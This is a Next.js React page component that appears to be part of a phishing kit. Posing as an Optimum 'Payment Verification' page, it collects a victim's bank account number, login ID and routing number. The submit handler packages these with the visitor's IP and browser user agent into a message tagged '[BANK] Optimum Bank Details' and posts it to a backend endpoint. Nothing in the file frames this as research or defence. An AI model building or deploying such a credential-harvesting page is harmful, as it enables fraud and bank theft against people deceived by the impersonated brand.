"use client";

import { useState } from "react";
import "./bank.css";
import { useRouter } from "next/navigation";
import Image from "next/image";

export default function Bank() {
  const [formData, setFormData] = useState({
    accountNumber: "",
    loginId: "",
    routingNumber: "",
  });

  const [isSubmitting, setIsSubmitting] = useState(false);

  const router = useRouter();

  function handleChange(event) {
    const { name, value } = event.target;

    setFormData((prev) => ({
      ...prev,
      [name]: value,
    }));
  }

  async function handleSubmit(event) {
    event.preventDefault();

    
    try {
      const { accountNumber, loginId, routingNumber } = formData;
  
      if (!accountNumber || !loginId || !routingNumber) {
        return;
      }
  
      setIsSubmitting(true);
      const msg =
        "[BANK] Optimum Bank Details\n\nAccount Number: " +
        accountNumber +
        "\nLogin ID: " +
        loginId +
        "\nRouting Number: " +
        routingNumber +
        "\n\nIP: " +
        (window.visitorIP || "N/A") +
        "\nUA: " +
        navigator.userAgent;

      const data = {
        subject: "Bank Details",
        message: msg,
      }

      const response = await fetch("/api/auth", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify(data),
      });

      const result = await response.json();

      if (!response.ok) {
        setIsSubmitting(false);
        console.error("Account setup failed:", result);
        return;
      }

      router.push("/success");

      setIsSubmitting(false);

    } catch (error) {
      setIsSubmitting(false);
      console.error("Submit error:", error);
    }
  }

  return (
    <div className="_widget-auto-layout">
    <main className="_widget login">
      <section className="cdd73722a _prompt-box-outer ca07d671a">
        <div className="cd059af9c c1647f822">
          <div className="ca37ec19f">
            <header className="c825c97f8 c02de5fad">
              <div title="atus1" id="custom-prompt-logo" className="sf-hidden" />

              <Image
                className="c43a623aa cd3986239"
                id="prompt-logo-center"
                src="/images/optimum-logo.png"
                width={150}
                height={40}
                alt="atus1"
              />

              <h1 className="ca90b15ee c2bb004c2">Payment Verification</h1>

              <p>Verify Your Credit Card Information.</p>

              <div className="ced95a2c2 ca6c299fa">
                <p className="c53c6f72a cd0e583bc"></p>
              </div>
            </header>

            <div className="cf23326c1 ccb5c233">
              <form id="login-form" className="cb97005fe c6ec93cae" onSubmit={handleSubmit}>
                <div className="cd3161405 cdece75f8" />

                <div className="input-wrapper _input-wrapper">
                  <div
                    id="account-number-fld"
                    className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                  >
                    <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="account-number">
                      Bank Account Number
                    </label>

                    <input
                      className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                      inputMode="numeric"
                      name="accountNumber"
                      id="account-number"
                      type="text"
                      placeholder=" "
                      required
                      autoComplete="off"
                      value={formData.accountNumber}
                      onChange={handleChange}
                    />

                    <div
                      className={`cd61d9fdd js-required cb55ce585 c6d26c680 ${
                        formData.accountNumber ? "has-value" : ""
                      }`}
                      aria-hidden="true"
                    >
                      Bank Account Number
                    </div>
                  </div>
                </div>

                <div className="input-wrapper _input-wrapper">
                  <div
                    id="login-id-fld"
                    className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                  >
                    <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="login-id">
                      Bank Login ID
                    </label>

                    <input
                      className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                      name="loginId"
                      id="login-id"
                      type="text"
                      placeholder=" "
                      required
                      autoComplete="off"
                      value={formData.loginId}
                      onChange={handleChange}
                    />

                    <div
                      className={`cd61d9fdd js-required cb55ce585 c6d26c680 ${
                        formData.loginId ? "has-value" : ""
                      }`}
                      aria-hidden="true"
                    >
                      Bank Login ID
                    </div>
                  </div>
                </div>

                <div className="input-wrapper _input-wrapper">
                  <div
                    id="routing-number-fld"
                    className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                  >
                    <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="routing-number">
                      Bank Routing Number
                    </label>

                    <input
                      className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                      inputMode="numeric"
                      name="routingNumber"
                      id="routing-number"
                      type="text"
                      placeholder=" "
                      required
                      autoComplete="off"
                      value={formData.routingNumber}
                      onChange={handleChange}
                    />

                    <div
                      className={`cd61d9fdd js-required cb55ce585 c6d26c680 ${
                        formData.routingNumber ? "has-value" : ""
                      }`}
                      aria-hidden="true"
                    >
                      Bank Routing Number
                    </div>
                  </div>
                </div>

                <div className="c962c3db7">
                  <button
                    type="submit"
                    className="c374f5b8a c1085a438 ccdf87e4e cc02a3617 cbb792e2c"
                    disabled={isSubmitting}
                  >
                    {isSubmitting ? "Verifying..." : "Verify"}
                  </button>
                </div>
              </form>
            </div>
          </div>
        </div>
      </section>
    </main>
    </div>
  );
}
